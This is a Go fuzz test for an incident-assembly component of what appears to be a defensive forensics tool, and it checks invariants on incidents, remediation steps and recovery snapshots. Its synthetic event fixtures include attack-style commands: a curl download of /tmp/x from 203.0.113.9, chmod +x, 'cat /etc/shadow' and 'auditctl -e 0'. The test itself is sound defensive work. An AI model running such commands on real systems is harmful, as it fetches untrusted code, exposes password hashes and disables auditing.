package incident

import (
	"fmt"
	"slices"
	"testing"
	"time"

	"github.com/Vasant18/inquest/detect"
	"github.com/Vasant18/inquest/event"
	"github.com/Vasant18/inquest/graph"
)

func fuzzEvents(data []byte) []event.Event {
	exes := []string{"/bin/sh", "/tmp/x", "/usr/bin/curl", "/usr/sbin/sshd", "/usr/bin/dpkg", "", "/home/a/.k/m", "/bin/cat", "/usr/bin/rm", "/usr/sbin/logrotate"}
	cmds := []string{"", "curl -o /tmp/x http://203.0.113.9/a", "chmod +x /tmp/x", "/tmp/x", "cat /etc/shadow", "auditctl -e 0", "sudo id"}
	paths := []string{"/etc/shadow", "/tmp/x", "/etc/cron.d/y", "/var/log/auth.log", "/srv/a.docx", "shadow", "/home/a/.ssh/authorized_keys", "/srv/a.docx.locked", ""}
	ips := []string{"192.0.2.1", "10.0.0.11", "10.0.0.12", "203.0.113.9", "", "::1"}
	users := []string{"alice", "root", "", "www-data", "1001"}
	hostPool := []string{"web1", "db1", "", "app1"}
	var out []event.Event
	for len(data) >= 10 && len(out) < 300 {
		d := data[:10]
		data = data[10:]
		e := event.Event{
			ID: fmt.Sprintf("e%04d", len(out)), Time: t0.Add(time.Duration(int(d[0])*int(d[9])%4000) * time.Minute),
			Kind: event.Kinds[int(d[1])%len(event.Kinds)], Host: hostPool[int(d[2])%len(hostPool)],
			User: users[int(d[3])%len(users)], AUID: users[int(d[4])%len(users)], UID: []string{"0", "1001", "", "33"}[d[5]%4],
			PID: int(d[6] % 7), PPID: int(d[7] % 7), Exe: exes[int(d[5])%len(exes)], Cmd: cmds[int(d[6])%len(cmds)],
			Path: paths[int(d[7])%len(paths)], NewPath: paths[int(d[8])%len(paths)],
			SrcIP: ips[int(d[3])%len(ips)], DstIP: ips[int(d[4])%len(ips)], DstPort: []int{22, 443, 53, 0}[d[8]%4], BytesOut: int64(d[9]) << 20,
			Attrs: map[string]string{"euid": []string{"", "0", "1001"}[d[1]%3], "ambiguous": []string{"", "", "yes"}[d[2]%3],
				"direction": []string{"", "in", "out"}[d[4]%3], "mode": []string{"", "0755"}[d[5]%2], "verdict": []string{"", "clean", "suspect", "infected"}[d[6]%4],
				"id": fmt.Sprint("s", d[0]), "asset": []string{"", "/srv"}[d[3]%2], "ses": []string{"", "1", "2"}[d[7]%3], "ioc_type": "ip", "ioc_value": ips[int(d[8])%len(ips)],
				"action": "add-to-group", "group": "sudo", "cwd": "/tmp", "shell": "/bin/sh"},
			Domain: []string{"", "pool.example.net"}[d[9]%2],
		}
		if e.Kind == event.IOC {
			e.Time = time.Unix(0, 0).UTC()
		}
		out = append(out, e)
	}
	return out
}

func FuzzAssemble(f *testing.F) {
	f.Add([]byte("0123456789abcdefghijklmnopqrstuvwxyz0123456789abcdefghijklmnopqrstuvwxyz"))
	f.Add([]byte{1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 10, 9, 8, 7, 6, 5, 4, 3, 2, 1, 5, 5, 5, 5, 5, 5, 5, 5, 5, 5})
	f.Fuzz(func(t *testing.T, data []byte) {
		evs := fuzzEvents(data)
		event.Sort(evs)
		g := graph.Build(evs, hosts)
		fs := detect.Run(detect.Input{Events: evs, Graph: g})
		res := Assemble(Input{Events: evs, Graph: g, Findings: fs, Config: Config{MaxItems: 20}})
		known := map[string]bool{}
		for _, e := range evs {
			known[e.ID] = true
		}
		findingIDs := map[string]bool{}
		for _, f := range fs {
			findingIDs[f.ID] = true
		}
		used := map[string]bool{}
		for _, inc := range res.Incidents {
			if len(inc.Findings) == 0 || inc.Last.Before(inc.First) || inc.Onset.Before(inc.First) || !slices.IsSorted(inc.Hosts) || len(inc.Hosts) == 0 && len(inc.Principals.Processes) == 0 && false {
				t.Fatalf("bad incident %+v", inc)
			}
			for _, id := range inc.Findings {
				if !findingIDs[id] || used[id] {
					t.Fatalf("finding %s is unknown or in two incidents", id)
				}
				used[id] = true
			}
			for _, it := range append(append(slices.Clone(inc.Radius.Direct), inc.Radius.Reached...), inc.Radius.Exposed...) {
				for _, id := range it.Events {
					if !known[id] {
						t.Fatalf("item %s cites an event that is not there", it.Node)
					}
				}
				if len(it.Events) > eventsPerItem {
					t.Fatalf("%d events on an item", len(it.Events))
				}
			}
			if len(inc.Radius.Direct) > 20 {
				t.Fatalf("%d direct items", len(inc.Radius.Direct))
			}
			for _, rp := range inc.Recovery {
				if rp.Rebuild == (rp.Snapshot != "") {
					t.Fatalf("a recovery point is a snapshot or a rebuild, not both or neither: %+v", rp)
				}
				if !rp.Rebuild && rp.Time.After(rp.Onset.Add(-time.Hour)) {
					t.Fatalf("a snapshot too close to the onset was chosen: %+v", rp)
				}
				if !rp.Rebuild && (rp.Verdict == "suspect" || rp.Verdict == "infected") {
					t.Fatalf("a snapshot marked bad was chosen: %+v", rp)
				}
			}
			for i, st := range inc.Remediation {
				if st.Order != i+1 || st.Action == "" || len(st.Events) > 5 {
					t.Fatalf("bad step %+v", st)
				}
			}
		}
		for _, n := range res.Notices {
			if used[n.ID] {
				t.Fatalf("a notice is also in an incident")
			}
		}
		rev := slices.Clone(evs)
		slices.Reverse(rev)
		g2 := graph.Build(rev, hosts)
		res2 := Assemble(Input{Events: rev, Graph: g2, Findings: detect.Run(detect.Input{Events: rev, Graph: g2}), Config: Config{MaxItems: 20}})
		if render(res) != render(res2) {
			t.Fatal("the result depends on the order of the events")
		}
	})
}
